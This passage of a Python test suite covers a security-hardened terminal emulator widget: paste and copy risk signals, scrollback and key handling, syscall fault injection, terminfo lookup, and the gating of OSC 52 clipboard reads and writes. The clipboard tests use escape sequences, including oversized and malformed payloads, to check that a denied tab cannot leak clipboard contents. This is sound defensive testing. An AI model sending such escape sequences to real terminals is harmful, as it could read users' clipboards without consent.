ok(_nvrisk, "paste 'never' of risky text emits the unreviewed-risk signal")
_nvrisk.clear()
_nvsent.clear()
_nvm2 = QMimeData()
_nvm2.setText('ls -la')                              # clean ASCII: not risky
_nv.insertFromMimeData(_nvm2)
ok(not _nvrisk, "paste 'never' of clean ASCII does not emit the risk signal")
# copy 'never' of a risky (unicode) selection keeps it + emits the risk signal
_cv = SecureTerminal(command='/bin/cat')
_cv.apply_mode('show')
_cv.apply_copy_warn('never')
feed_output(_cv, 'caf\u00e9\n'.encode('utf-8'))
_cv.selectAll()
_cvrisk = []
_cv.unreviewed_risk.connect(lambda: _cvrisk.append(1))
_cv.copy()
ok(_cvrisk, "copy 'never' of risky text emits the unreviewed-risk signal")

# --- reset_caret with no output cursor snaps to the document end --------------
_rc = SecureTerminal(command='/bin/cat')
feed_output(_rc, b'line1\nline2\n')          # document content so start != end
_rc._out_cursor = None
_rctc = _rc.textCursor(); _rctc.setPosition(0); _rc.setTextCursor(_rctc)   # caret at start
_rc.reset_caret()
# non-vacuous: assert the caret ACTUALLY landed at the document end (the else branch
# ran), not merely that reset_caret did not raise. A broken else leaves it at start.
ok(_rc.textCursor().atEnd() and not _rc.textCursor().atStart(),
   'reset_caret: with no output cursor it snaps the caret to the document end')

# reset_caret(keep_view=True) preserves a scrolled-up view (a mouse click must not snap the
# scrollback to the live bottom); the default still snaps the view to the output cursor.
_rck = SecureTerminal(command='/bin/cat')
_rck.resize(600, 200)
_rck.show()
APP.processEvents()
feed_output(_rck, b''.join([b'kv line %d\r\n' % _i for _i in range(200)]))
_rck._force_current_frame()
APP.processEvents()
_rckbar = _rck.verticalScrollBar()
_rckbar.setValue(_rckbar.maximum() // 2)       # scroll up off the bottom
APP.processEvents()
_rckheld = _rckbar.value()
ok(0 < _rckheld < _rckbar.maximum(), 'reset_caret: precondition -- scrolled to the middle')
_rck.reset_caret(keep_view=True)
eq(_rckbar.value(), _rckheld,
   'reset_caret(keep_view=True) keeps a scrolled-up view put (a click never snaps to bottom)')
ok(_rck._out_cursor is not None
   and _rck.textCursor().position() == _rck._out_cursor.position(),
   'reset_caret(keep_view=True) still returns the caret to the output cursor')
_rck.reset_caret()
ok(_rckbar.value() > _rckheld,
   'reset_caret() default snaps the view down toward the output cursor (not preserved)')

# --- defensive syscall guards, fault-injected ---------------------------------
import os as _os

# shutdown tolerates an already-closed fd and a dead pid (close/kill/waitpid)
_sd = SecureTerminal(command='/bin/cat')
_rp, _wp = os.pipe()
os.close(_rp)
os.close(_wp)
if _sd._fd is not None:
    os.close(_sd._fd)
_sd._fd = _rp                               # already closed -> os.close raises
_sd._pid = 999999                           # no such pid -> kill/waitpid raise
_sd.shutdown()
ok(_sd._fd is None and _sd._pid is None,
   'shutdown: tolerates a closed fd and a dead pid')

# _write is a safe no-op with no fd, and drops output on a closed fd
_wt2 = SecureTerminal(command='/bin/cat')
if _wt2._fd is not None:
    os.close(_wt2._fd)
_wt2._fd = None
_wt2._write(b'x')                           # no fd -> return
_rp2, _wp2 = os.pipe()
os.close(_rp2)
os.close(_wp2)
_wt2._fd = _wp2                             # closed fd -> os.write OSError -> dropped
_wt2._write(b'x')
ok(True, '_write: safe no-op with no fd, and drops output on a closed fd')

# cwd / foreground helpers survive an OS error reading /proc
_cw = SecureTerminal(command='/bin/cat')
_o_readlink = _os.readlink
_o_getpgid = _os.getpgid
# Force a deterministic, truthy foreground pgrp so the readlink/getpgid fault-
# injections below are ALWAYS reached: a freshly-spawned cat's tcgetpgrp can briefly
# be unset (the setsid race), which would skip these defensive except branches. The
# cat's real _pid is left intact (non-None) so has_foreground_program reaches getpgid.
_cw._foreground_pgrp = lambda: os.getpid()


def _raise_os(*_a, **_k):
    raise OSError('injected')


try:
    _os.readlink = _raise_os
    ok(_cw.cwd_basename() is None, 'cwd_basename: a /proc read error -> None')
    _os.getpgid = lambda *_a, **_k: (_ for _ in ()).throw(ProcessLookupError())
    ok(not _cw.has_foreground_program(),
       'has_foreground_program: a reaped shell (getpgid fails) -> False')
finally:
    _os.readlink = _o_readlink
    _os.getpgid = _o_getpgid

# cwd_basename: the home directory renders as '~'
_cw2 = SecureTerminal(command='/bin/cat')
_cw2._pid = 1
_cw2._spawn_starttime = None    # focus on the ~ mapping: disable the pid-reuse identity
#                                 guard (its documented no-baseline fallback), since _pid=1
#                                 is a mock that would else fail the /proc start-time check.
_cw2._foreground_pgrp = lambda: None
try:
    _os.readlink = lambda *_a, **_k: os.path.expanduser('~')  # type: ignore[assignment]
    eq(_cw2.cwd_basename(), '~', 'cwd_basename: the home directory shows as ~')
finally:
    _os.readlink = _o_readlink

# --- a few testable feature branches ------------------------------------------
# _raw scrollback is capped (drop the oldest) when it overflows
_rw = SecureTerminal(command='/bin/cat')
_rw._raw = 'x' * (_rw._RAW_MAX + 10)
_rw._echo_caret('^C')
ok(len(_rw._raw) <= _rw._RAW_MAX, '_echo_caret caps the retained raw output')
## A3: Close _rw instance after one-shot use to prevent pty child leak
_rw.close()

# createMimeDataFromSelection returns a mime object
_ms = SecureTerminal(command='/bin/cat')
_ms._append('hello world')
_ms.selectAll()
ok(_ms.createMimeDataFromSelection() is not None,
   'createMimeDataFromSelection returns the selection as mime data')

# a double-click NOT on a marking falls through to the base handler
_dc2 = SecureTerminal(command='/bin/cat')
_dc2._append('plain')
_dbl2 = QMouseEvent(QEvent.Type.MouseButtonDblClick, QPointF(1, 1),
                    Qt.MouseButton.LeftButton, Qt.MouseButton.LeftButton,
                    Qt.KeyboardModifier.NoModifier)
_dc2.mouseDoubleClickEvent(_dbl2)
ok(True, 'double-click off a marking uses the default handler')

# --- OSC colour + clipboard-read handling -------------------------------------
_oc = SecureTerminal(command='/bin/cat')
eq(_oc._parse_osc_color(b'rgb:ab/cd/ef'), '#abcdef', 'OSC colour rgb: form parsed')
eq(_oc._parse_osc_color(b'#123456'), '#123456', 'OSC colour #hex form parsed')
eq(_oc._parse_osc_color(b'red'), '#ff0000', 'OSC colour name parsed')
ok(_oc._parse_osc_color(b'not-a-colour') is None, 'OSC colour: garbage -> None')
_oc._osc_color(4, b'1;rgb:ff/00/00')        # a valid palette override
ok(_oc._osc_palette.get(1) == '#ff0000', 'OSC 4 sets a palette index')
_oc._osc_color(4, b'no-semicolon')          # malformed -> ignored
_oc._osc_color(4, b'x;rgb:00/00/00')        # non-digit index -> ignored
_oc._osc_color(10, b'rgb:00/ff/00')         # default fg
_oc._osc_color(11, b'rgb:00/00/ff')         # default bg
_oc._osc_color(12, b'rgb:ff/ff/00')         # cursor
_oc._osc_color(10, b'garbage')              # unparseable -> ignored
ok('fg' in _oc._osc_palette and 'bg' in _oc._osc_palette,
   'OSC 10/11/12 override the default fg/bg/cursor colours')
# the CURSOR must take its colour from OSC 12 ('cursor'), not OSC 10 ('fg'): fg is green
# above, cursor is yellow, so _cursor_color must be yellow (regression: it read 'fg').
from PyQt6.QtGui import QColor as _QC_cur                       # noqa: E402
ok(_oc._cursor_color() == _QC_cur('#ffff00'),
   'OSC 12 re-tints the cursor (not OSC 10 fg) -- _cursor_color reads the cursor slot')

# OSC 52 clipboard-read gating: off / approved / denied / global-always / ask-once. Each
# branch is VERIFIED to write (or NOT write) a real \x1b]52;c; reply -- asserting nothing
# let a denied-branch leak or an approved silent-fail pass unnoticed.
_ocw = spy_writes(_oc)
_has_read_reply = lambda: any(b'\x1b]52;c;' in _w for _w in _ocw)
_oc._osc['osc_clipboard_read'] = False
_ocw.clear(); _oc._osc_clipboard_read()     # feature off
ok(not _has_read_reply(), 'OSC 52 read: feature OFF replies nothing (no clipboard exfil)')
_oc._osc['osc_clipboard_read'] = True
_oc._clipboard_read = True
_oc._last_clip_read = 0                      # clear the anti-flood rate-limit for this reply
_ocw.clear(); _oc._osc_clipboard_read()     # approved
ok(_has_read_reply(), 'OSC 52 read: an APPROVED tab replies with the clipboard')
_oc._clipboard_read = False
_ocw.clear(); _oc._osc_clipboard_read()     # denied
ok(not _has_read_reply(), 'OSC 52 read: a DENIED tab replies nothing (no exfil)')
_oc._clipboard_read = None
_oc._clipboard_read_always = True
_oc._last_clip_read = 0                      # clear the rate-limit again (else this is throttled)
_ocw.clear(); _oc._osc_clipboard_read()     # global always-allow
ok(_has_read_reply(), 'OSC 52 read: global always-allow replies')
_oc._clipboard_read = None
_oc._clipboard_read_always = False
_ocw.clear()
_creq2: list[int] = []
_oc.clipboard_read_requested.connect(lambda: _creq2.append(1))
_oc._osc_clipboard_read()                   # ask once -> raise the request, no reply yet
ok(_creq2 and _oc._clipboard_read == 'pending' and not _has_read_reply(),
   'OSC 52 read: an un-granted tab asks once and never replies')

# feed guards: no pyte stream (line mode), an empty chunk, alt-leave with no save
_lm = SecureTerminal(command='/bin/cat')    # line mode -> _stream is None
_lm._feed_stream(b'anything')
_oc._feed_bytes(b'')
_oc._alt_leave()                            # _alt_saved is None -> returns
ok(True, 'feed guards: no stream, empty chunk and alt-leave-without-save are safe')
## A3: close after last use (prevent pty child leak); _oc drove the OSC/clipboard block
## on a LIVE instance so the negative "no exfil" replies were not masked by a closed fd.
_oc.close()
_lm.close()

# --- more terminal branches ----------------------------------------------------
import fcntl as _fcntl                                          # noqa: E402
from PyQt6.QtGui import QHelpEvent                              # noqa: E402
from PyQt6.QtCore import QPoint                                 # noqa: E402

# apply_zoom while in grid mode schedules a repaint
_gz = SecureTerminal(command='/bin/cat')
_gz.apply_tui(True)
feed_output(_gz, b'\x1b[?1049h')            # alt screen -> grid mode
_gz.apply_zoom(150)
ok(_gz.current_zoom() == 150, 'apply_zoom in grid mode applies the zoom level')

# _set_winsize: no-fd short-circuit and an ioctl error are both swallowed
_sw = SecureTerminal(command='/bin/cat')
_sw._set_winsize(80, 24)                     # succeeds on a real pty
_sw._set_winsize(70000, 70000)               # oversized: clamped to 0xFFFF, no struct.error (#9)
_o_ioctl = _fcntl.ioctl
try:
    _fcntl.ioctl = lambda *_a, **_k: (_ for _ in ()).throw(OSError())
    _sw._set_winsize(80, 24)                 # ioctl raises -> swallowed
finally:
    _fcntl.ioctl = _o_ioctl
_sw._fd = None
_sw._set_winsize(80, 24)                     # no fd -> return
ok(True, '_set_winsize tolerates a closed pty and an ioctl error')

# apply_markings toggles and re-renders only on a real change
_am = SecureTerminal(command='/bin/cat')
_am_was = _am.markings_enabled()
_am.apply_markings(not _am_was)
ok(_am.markings_enabled() == (not _am_was),
   'apply_markings toggles the markings state on a change')

# _end_sync_update is a no-op when no synchronized update is open
_es = SecureTerminal(command='/bin/cat')
_es._end_sync_update()
ok(True, '_end_sync_update: nothing open -> no-op')

# _render_tui is a no-op with no pyte screen (line mode)
_rt2 = SecureTerminal(command='/bin/cat')
_rt2._render_tui()
ok(True, '_render_tui: no screen -> no-op')

# _on_readable swallows a spurious EAGAIN (non-blocking read not ready)
_or = SecureTerminal(command='/bin/cat')
_o_read = _os.read
try:
    _os.read = lambda *_a, **_k: (_ for _ in ()).throw(BlockingIOError())
    _or._on_readable()                       # EAGAIN -> return, no crash
finally:
    _os.read = _o_read
ok(True, '_on_readable: a not-ready non-blocking fd is handled')

# Shift+PageUp/PageDown scroll the scrollback (line mode); plain PageUp/PageDown
# forward to the shell as \e[5~/\e[6~ (asserted in test_widget.py)
_pg = SecureTerminal(command='/bin/cat')
_pg.resize(600, 200)
_pg.show()
for _pgi in range(200):
    _pg._append('pgline %d\n' % _pgi)
_pgbar = _pg.verticalScrollBar()
_pg_bottom = _pgbar.value()                  # at the bottom after the output
key(_pg, Qt.Key.Key_PageUp, mods=Qt.KeyboardModifier.ShiftModifier)
_pg_up = _pgbar.value()
key(_pg, Qt.Key.Key_PageDown, mods=Qt.KeyboardModifier.ShiftModifier)
ok(_pg_up < _pg_bottom and _pgbar.value() > _pg_up,
   'Shift+PageUp/PageDown drive the scrollbar (up, then back down)')

# in TUI mode a plain key is encoded as VT input (keyPressEvent -> _tui_key)
_tk2 = SecureTerminal(command='/bin/cat')
_tk2.apply_tui(True)
_tks2 = spy_writes(_tk2)
key(_tk2, Qt.Key.Key_A, 'a')
ok(_tks2 == [b'a'], 'TUI mode: keyPressEvent routes a plain key through _tui_key')

# a MODIFIED cursor/End key is CSI-encoded so the child sees the modifier -- e.g.
# claude-code's Ctrl+End "jump to bottom" (ESC[1;5F). Bare End stays ESC[F.
_tkm = SecureTerminal(command='/bin/cat')
_tkm.apply_tui(True)
_tkms = spy_writes(_tkm)
key(_tkm, Qt.Key.Key_End, mods=Qt.KeyboardModifier.ControlModifier)
key(_tkm, Qt.Key.Key_End, mods=Qt.KeyboardModifier.ShiftModifier)
key(_tkm, Qt.Key.Key_Up, mods=Qt.KeyboardModifier.ControlModifier)
key(_tkm, Qt.Key.Key_End)
eq(_tkms, [b'\x1b[1;5F', b'\x1b[1;2F', b'\x1b[1;5A', b'\x1b[F'],
   'TUI: a modified cursor/End key is CSI-encoded (Ctrl+End=ESC[1;5F); bare End=ESC[F')

# Shift+PageUp/PageDown are the LOCAL scrollback override in TUI mode too (konsole
# parity, matching Shift+wheel): they scroll THIS terminal and are NEVER forwarded
# to the child -- even though a plain PageUp IS sent to it as VT input. Regression:
# a full-screen program (a shell / Claude Code) used to swallow them. Shift+Home/End
# stay modified cursor keys to the child in TUI (asserted in the _tkm block above).
_tsc = SecureTerminal(command='/bin/cat', tui=True)
_tsc.resize(600, 200)
_tsc.show()
for _tsci in range(200):
    _tsc._append('tuiline %d\n' % _tsci)
_tscbar = _tsc.verticalScrollBar()
_tsc_bottom = _tscbar.value()                # at the bottom after the output
ok(not _tsc._grid_fixed_canvas(),
   'canary: a TUI buffer with real scrollback is NOT a fixed canvas (the scroll path below)')
_tscsent = spy_writes(_tsc)
key(_tsc, Qt.Key.Key_PageUp, mods=Qt.KeyboardModifier.ShiftModifier)
_tsc_up = _tscbar.value()
ok(_tsc_up < _tsc_bottom, 'TUI: Shift+PageUp scrolls the local scrollback up')
eq(_tscsent, [], 'TUI: Shift+PageUp is a local scroll, nothing sent to the child')
key(_tsc, Qt.Key.Key_PageDown, mods=Qt.KeyboardModifier.ShiftModifier)
ok(_tscbar.value() > _tsc_up, 'TUI: Shift+PageDown scrolls the local scrollback back down')
eq(_tscsent, [], 'TUI: Shift+PageDown is local too, nothing sent to the child')
key(_tsc, Qt.Key.Key_PageUp)                 # plain PageUp still reaches the child
eq(_tscsent, [b'\x1b[5~'], 'TUI: plain PageUp is forwarded to the child as VT input')

# ALT-SCREEN fall-through: the alternate screen has NO scrollback (the app owns paging),
# so Shift+PageUp/Down fall THROUGH to the child as VT input (konsole AppScreen). This is
# the ONE primary-vs-alt exception; the primary-buffer fixed-canvas case below does NOT
# leak to the child.
_fx = SecureTerminal(command='/bin/cat', tui=True)
_fx.resize(500, 300)
_fx.show()
feed_output(_fx, b'\x1b[?1049h\x1b[H' + b'\r\n'.join(('ROW%02d' % _i).encode() for _i in range(16)))
_fx._render_tui()
APP.processEvents()
ok(_fx._grid_fixed_canvas(), 'canary: the alt screen is a fixed canvas')
ok(_fx._alt_screen, 'canary: the alt screen is active')
_fxbar = _fx.verticalScrollBar()
_fx_top = _fxbar.value()
_fxsent = spy_writes(_fx)
key(_fx, Qt.Key.Key_PageDown, mods=Qt.KeyboardModifier.ShiftModifier)
ok(_fxsent, 'alt screen: Shift+PageDown reaches the child, not consumed as a local scroll')
eq(_fxbar.value(), _fx_top, 'alt screen: the program top row stays pinned (no spurious scroll)')

# agy-found F1 regression: in TUI mode on the PRIMARY buffer with less than one screen of
# output (blockCount <= _grid_rows: a fixed canvas, but NOT the alt screen) Shift+PageUp/
# Down must be CONSUMED locally and NEVER forwarded to the child -- a bash prompt reads a
# raw \e[5~ / \e[6~ as history-search-backward. 3caf37b fell THROUGH to the child here.
# The scroll is also SUPPRESSED (not merely unsent): such a canvas carries the spurious
# 1-row scrollbar range ScrollBarAlwaysOff hides but does not clear, which a page-scroll
# would ride, shoving the program's own row 0 off the top (the codex-found shove). So the
# key is swallowed with no scroll and no byte to the child.
_f1 = SecureTerminal(command='/bin/cat', tui=True)
_f1.resize(500, 300)
_f1.show()
feed_output(_f1, b'\x1b[H' + b'\r\n'.join(('row%02d' % _i).encode() for _i in range(4)))
_f1._render_tui()
APP.processEvents()
ok(_f1._grid_fixed_canvas(), 'canary: a sub-screen TUI primary grid is a fixed canvas')
ok(not _f1._alt_screen, 'canary: the F1 case is the primary buffer, not the alt screen')
_f1bar = _f1.verticalScrollBar()
_f1_top = _f1bar.value()
_f1sent = spy_writes(_f1)
key(_f1, Qt.Key.Key_PageUp, mods=Qt.KeyboardModifier.ShiftModifier)
key(_f1, Qt.Key.Key_PageDown, mods=Qt.KeyboardModifier.ShiftModifier)
eq(_f1sent, [],
   'TUI primary sub-screen: Shift+PageUp/Down consumed locally, nothing sent to the child')
eq(_f1bar.value(), _f1_top,
   'TUI primary sub-screen: no spurious scroll (program row 0 stays pinned)')
key(_f1, Qt.Key.Key_PageUp)                  # plain PageUp (no Shift) still reaches the child
eq(_f1sent, [b'\x1b[5~'], 'TUI primary sub-screen: plain PageUp still forwarded to the child')

# a tooltip over empty space (no codepoint) hides any tip
_tt = SecureTerminal(command='/bin/cat')
_hv = QHelpEvent(QEvent.Type.ToolTip, QPoint(3, 3), _tt.mapToGlobal(QPoint(3, 3)))
_tt.event(_hv)
ok(True, 'a tooltip over empty space hides the tip without error')

# stop any repeating timers these grid/TUI terminals started, so they do not
# fire into the offscreen platform's static teardown (which would crash a
# process that has otherwise passed cleanly)
for _tstop in (_gz, _tk2, _rt2, _es, _am, _tsc, _fx, _f1):
    for _tmr in ('_render_timer', '_sync_timer'):
        _t = getattr(_tstop, _tmr, None)
        if _t is not None:
            _t.stop()

# --- terminfo source lookup ---------------------------------------------------
from secure_terminal.terminal import _terminfo_source           # noqa: E402
ok(_terminfo_source() is None or isinstance(_terminfo_source(), str),
   '_terminfo_source resolves a path or returns None')

# createMimeDataFromSelection with no selection delegates to the base handler
_nm = SecureTerminal(command='/bin/cat')
_nm.moveCursor(QTextCursor.MoveOperation.End)
ok(_nm.createMimeDataFromSelection() is not None,
   'copy with no selection delegates to the base handler')

# terminate_foreground: refuses our own group; only-the-shell is a no-op; killpg error -> False
# refuses to signal secure-terminal's OWN process group (defensive self-kill guard).
_tfo = SecureTerminal(command='/bin/cat')
_tfo._pid = os.getpid()
_tfo._foreground_pgrp = lambda: os.getpgrp()
ok(not _tfo.terminate_foreground(),
   'terminate_foreground: refuses to signal our own process group')
_tfo.close()
# only the shell in the foreground (login shell, fg pgrp == the shell's own pgrp,
# in a session of its own so it is NOT our group) -> a no-op that signals nothing.
_tfs = _subprocess.Popen(['sleep', '30'], start_new_session=True)
pump(60)
_tfw = SecureTerminal(command='/bin/cat')
_tfw._command = None                        # login-shell semantics for this branch
_tfw._pid = _tfs.pid
# Align the exe baseline to the stand-in child: a real login shell's _spawn_exe matches
# its own _pid, so _child_execd() reads "not exec'd" (a bare prompt). Without this, _pid
# points at 'sleep' while _spawn_exe is still '/bin/cat' -- an artificial mismatch that
# #35/#42's exec detection would (correctly) read as an exec-replace.
_tfw._spawn_exe = _tfw._read_exe(_tfs.pid)
_tfw._foreground_pgrp = lambda: os.getpgid(_tfs.pid)
ok(not _tfw.terminate_foreground(),
   'terminate_foreground: only the shell in the foreground -> no-op')
ok(_tfs.poll() is None,
   'terminate_foreground: the shell no-op signals nothing')
_tfw.close()
_tfs.terminate()
_tfs.wait()
# a killpg error (invalid pgrp) is reported as False.
_tf2w = SecureTerminal(command='/bin/cat')
_tf2w._pid = None
_tf2w._foreground_pgrp = lambda: 999999     # invalid pgrp -> killpg raises
ok(not _tf2w.terminate_foreground(),
   'terminate_foreground: a killpg error is reported as False')
_tf2w.close()

# _write retries after an EAGAIN on the non-blocking fd
_we = SecureTerminal(command='/bin/cat')
_wstate = {'n': 0}
_o_write2 = _os.write


def _flaky_write(fd, data):
    _wstate['n'] += 1
    if _wstate['n'] == 1:
        raise BlockingIOError()             # first call: kernel buffer not ready
    return _o_write2(fd, data)


try:
    _os.write = _flaky_write
    _we._write(b'hi')
finally:
    _os.write = _o_write2
ok(_wstate['n'] >= 2, '_write retries after an EAGAIN on the non-blocking fd')

# the grid-mode feed path caps the retained raw output
_bgt = SecureTerminal(command='/bin/cat')
_bgt.apply_tui(True)
feed_output(_bgt, b'\x1b[?1049h')            # grid mode
_bgt._raw = 'x' * _bgt._RAW_MAX               # already at the cap
feed_output(_bgt, b'y')                      # one more byte -> over cap -> trimmed
ok(len(_bgt._raw) <= _bgt._RAW_MAX, 'grid-mode feed caps the retained raw output')
_bgt._render_timer.stop()
_bgt._sync_timer.stop()

# --- OSC 52 clipboard WRITE (_osc_clipboard) ----------------------------------
import base64 as _b64                                           # noqa: E402
_ow = SecureTerminal(command='/bin/cat')
_ow._osc['osc_clipboard'] = True
# Each REJECT branch must leave the clipboard untouched (a sentinel), and only the valid
# base64 may write -- an ok(True) let an oversized/bad-base64 accept-and-write pass.
_owclip = _clipboard()
_owclip.setText('SENTINEL')
_ow._osc_clipboard(b'no-semicolon')                             # malformed -> ignored
ok(_owclip.text() == 'SENTINEL', 'OSC 52 write: a malformed (no ";") sequence does not write')
_ow._osc_clipboard(b'c;?')                                      # read/clear query -> declined
ok(_owclip.text() == 'SENTINEL', 'OSC 52 write: a c;? read/clear query does not write')
_ow._osc_clipboard(b'c;' + b'A' * 200000)                       # oversized -> declined
ok(_owclip.text() == 'SENTINEL', 'OSC 52 write: an oversized payload is declined, not written')
_ow._osc_clipboard(b'c;!!!not-base64!!!')                       # bad base64 -> ignored
ok(_owclip.text() == 'SENTINEL', 'OSC 52 write: an invalid-base64 payload is ignored')
_ow._osc_clipboard(b'c;' + _b64.b64encode(b'hello'))            # valid -> set clipboard
ok(_owclip.text() == 'hello', 'OSC 52 write: only a valid base64 payload sets the clipboard')

# _on_readable creates the pyte screen on demand in TUI mode
_mkw = SecureTerminal(command='/bin/cat')
_mkw.apply_tui(True)
_mkw._screen = None
feed_output(_mkw, b'hi')                    # tui_active + no screen -> _make_screen
ok(_mkw._screen is not None, '_on_readable builds the pyte screen on demand in TUI mode')
_mkw._render_timer.stop()
_mkw._sync_timer.stop()

# _place_grid_cursor is a no-op when the program hid the cursor
_pc = SecureTerminal(command='/bin/cat')
_pc.apply_tui(True)
feed_output(_pc, b'x')
ok(_pc._screen is not None, '_place_grid_cursor test built a pyte screen')
_pc._place_grid_cursor(_pc._screen)          # place the caret once, visible
_pc_pos = _pc.textCursor().position()
_pc._screen.cursor.hidden = True
_pc._screen.cursor.x = (_pc._screen.cursor.x + 3) % _pc._screen.columns   # program MOVES it
_pc._place_grid_cursor(_pc._screen)          # hidden -> must NOT follow the move
ok(_pc.textCursor().position() == _pc_pos and _pc._cursor_visible is False,
   '_place_grid_cursor leaves a hidden cursor where it was (caret unmoved, ours suppressed)')
_pc._render_timer.stop()
_pc._sync_timer.stop()

# the escape-drop (line mode) path also caps the retained raw output
_ed = SecureTerminal(command='/bin/cat')
_ed._raw = 'x' * _ed._RAW_MAX
feed_output(_ed, b'\x1b]0;title\x07z')      # an OSC the line-mode path drops
ok(len(_ed._raw) <= _ed._RAW_MAX, 'the escape-drop path caps the retained raw output')

# _terminfo_source returns None when no candidate file exists
_o_isfile = _os.path.isfile
try:
    _os.path.isfile = lambda _p: False  # type: ignore[assignment]
    ok(_terminfo_source() is None,
       '_terminfo_source: no candidate on disk -> None')
finally:
    _os.path.isfile = _o_isfile

# sound_file_allowed swallows a realpath OS error
_o_realpath = _os.path.realpath
try:
    _os.path.realpath = lambda *_a, **_k: (_ for _ in ()).throw(OSError())
    ok(not _term.sound_file_allowed('/some/path.wav'),
       'sound_file_allowed: a realpath error -> rejected, not raised')
finally:
    _os.path.realpath = _o_realpath

# _write bails out once its 2s deadline passes (a child that never drains input)
_wd = SecureTerminal(command='/bin/cat')
import time as _time                                            # noqa: E402
_o_write3 = _os.write
_o_mono = _time.monotonic
_mono_calls = {'n': 0}


def _mono_jump():
    _mono_calls['n'] += 1
    return 0.0 if _mono_calls['n'] == 1 else 100.0   # base, then past the deadline


try:
    _os.write = lambda *_a, **_k: (_ for _ in ()).throw(BlockingIOError())
    _time.monotonic = _mono_jump
    _wd_ret = _wd._write(b'z')              # always EAGAIN + deadline passed -> bail
finally:
    _os.write = _o_write3
    _time.monotonic = _o_mono
# Teeth (not a bare ok(True)): the bail returns 0 bytes written (distinct from len(data)=1
# for an all-written call), and the deadline is BOTH set and checked via monotonic, so the
# mock is consulted at least twice. A refactor switching _write's clock source leaves
# _mono_calls at 0 and trips the second assert instead of passing with a dead mock.
ok(type(_wd_ret) is int and _wd_ret == 0,
   '_write returns the INT 0 bytes-written on a deadline bail (not a bool: False==0 would '
   'pass a bare == 0, but a bool return breaks callers comparing the count to len(data))')
ok(_mono_calls['n'] >= 2,
   '_write consulted the mocked monotonic clock to set AND check its 2s deadline')

# --- terminfo directory: build-time entry, and tic-compiled on demand ---------
from secure_terminal.sanitize import MARK_KEY as _MK            # noqa: E402
# BOTH entries: cli_terminfo_dir only accepts a compilation that carries the
# -noedit entry too, because _child_term hands that TERM to the child on the
# strength of this probe -- a dir with just the base entry gave the shell a TERM
# with no compiled entry at all.
_TISRC = ('secure-terminal|test term,\n\tam,\n\tcols#80,\n\n'
          'secure-terminal-noedit|test term append-only,\n'
          '\tuse=secure-terminal,\n')
_o_ts = _term._terminfo_source
_o_cache = os.environ.get('XDG_CACHE_HOME')
try:
    # a compiled entry shipped next to the source is used directly
    _ti = tempfile.mkdtemp()
    with open(os.path.join(_ti, 'secure-terminal.ti'), 'w', encoding='utf-8') as _f:
        _f.write(_TISRC)
    os.makedirs(os.path.join(_ti, 's'))
    for _name in ('secure-terminal', 'secure-terminal-noedit'):
        with open(os.path.join(_ti, 's', _name), 'w', encoding='utf-8') as _f:
            _f.write('x')
    _term._terminfo_source = lambda: os.path.join(_ti, 'secure-terminal.ti')
    eq(_term.cli_terminfo_dir(), _ti,
       'cli_terminfo_dir: a build-time compiled entry is used as-is')
    # ...but a compilation carrying ONLY the base entry is NOT usable: line_edits
    # off would hand the child a TERM that does not resolve.
    os.remove(os.path.join(_ti, 's', 'secure-terminal-noedit'))
    os.environ['XDG_CACHE_HOME'] = tempfile.mkdtemp()
    ok(_term.cli_terminfo_dir() != _ti,
       'cli_terminfo_dir: a half compilation (no -noedit entry) is rejected')
    with open(os.path.join(_ti, 's', 'secure-terminal-noedit'), 'w',
              encoding='utf-8') as _f:
        _f.write('x')
    # otherwise it compiles the source into the user cache with tic
    _ti2 = tempfile.mkdtemp()
    _src2 = os.path.join(_ti2, 'secure-terminal.ti')
    with open(_src2, 'w', encoding='utf-8') as _f:
        _f.write(_TISRC)
    os.environ['XDG_CACHE_HOME'] = tempfile.mkdtemp()
    _term._terminfo_source = lambda: _src2
    ok(_term.cli_terminfo_dir() is not None,
       'cli_terminfo_dir: compiles the terminfo via tic on demand')
    # when the cache directory cannot even be created (its parent is a file), the
    # compile step raises and it falls back to None
    _ti3 = tempfile.mkdtemp()
    _src3 = os.path.join(_ti3, 'secure-terminal.ti')
    with open(_src3, 'w', encoding='utf-8') as _f:
        _f.write(_TISRC)
    _blkp = os.path.join(_ti3, 'blocker')
    with open(_blkp, 'w', encoding='utf-8') as _f:
        _f.write('x')
    os.environ['XDG_CACHE_HOME'] = os.path.join(_blkp, 'sub')   # parent is a file
    _term._terminfo_source = lambda: _src3
    ok(_term.cli_terminfo_dir() is None,
       'cli_terminfo_dir: an un-creatable cache dir falls back to None')
finally:
    _term._terminfo_source = _o_ts
    if _o_cache is None:
        os.environ.pop('XDG_CACHE_HOME', None)
    else:
        os.environ['XDG_CACHE_HOME'] = _o_cache

# _sync_display: re-entering grid mode with a cleared screen rebuilds it
_sd = SecureTerminal(command='/bin/cat')
_sd.apply_tui(True)
_sd._grid_shown = True
_sd._screen = None
_sd._sync_display()
ok(_sd._screen is not None, '_sync_display rebuilds a cleared pyte screen')
_sd._render_timer.stop()
_sd._sync_timer.stop()

# _delete_grid with scrollback above the live grid also eats the joining newline
_dg = SecureTerminal(command='/bin/cat')
_dg._append('l1\nl2\nl3\nl4\nl5')
_dg_bc = _dg.document().blockCount()
_dg._grid_rows = 2
_dg._delete_grid()
ok(_dg.document().blockCount() == _dg_bc - 2
   and 'l5' not in _dg.toPlainText() and 'l4' not in _dg.toPlainText()
   and _dg.toPlainText().endswith('l3'),
   '_delete_grid removes the 2 live grid rows AND the newline joining them (no blank tail)')

# C: pyte's Screen.resize truncates only the LIVE buffer, never history.top, so a scrolled-
# off row keeps its written width. A shrink THEN a full-document rebuild (a theme/mode/colour
# toggle, apply_scrollback, an alt-screen flip, or a keep_screen restart -- all redraw
# scrollback from pyte history via _reset_grid_view) rendered each history row at the SMALLER
# screen.columns and silently DROPPED the off-screen-right content pyte still holds. History
# rows must render at max(columns, their own extent).
_cw = SecureTerminal(command='/bin/cat', tui=True)
_cws = _cw._screen
_cws.reset()
_cws.resize(5, 100)                              # 5-row, 100-col screen
_cwide = 'M' + 'x' * 86 + 'Q'                    # 88 chars, boundary-tagged (extent 88)
for _ in range(12):                              # scroll wide rows off the top into history
    _cws.draw(_cwide)
    _cws.index()
    _cws.carriage_return()
ok(len(_cws.history.top) > 0
   and max(_cws.history.top[-1].keys(), default=-1) + 1 == 88,
   'C: a scrolled-off history row keeps its 88-col written extent (pyte does not narrow history)')
_cws.resize(5, 80)                               # SHRINK the live buffer BELOW the row width
_cw._reset_grid_view()                           # the full-document rebuild path
_cw._append_scrollback(_cws)
ok(_cwide in _cw.toPlainText(),
   'C: a history row wider than the shrunk screen renders in FULL on rebuild (no truncation)')
_cw.close()

# _fmt_from_key: a marking carrying no colour yields a plain format
_ff = SecureTerminal(command='/bin/cat')
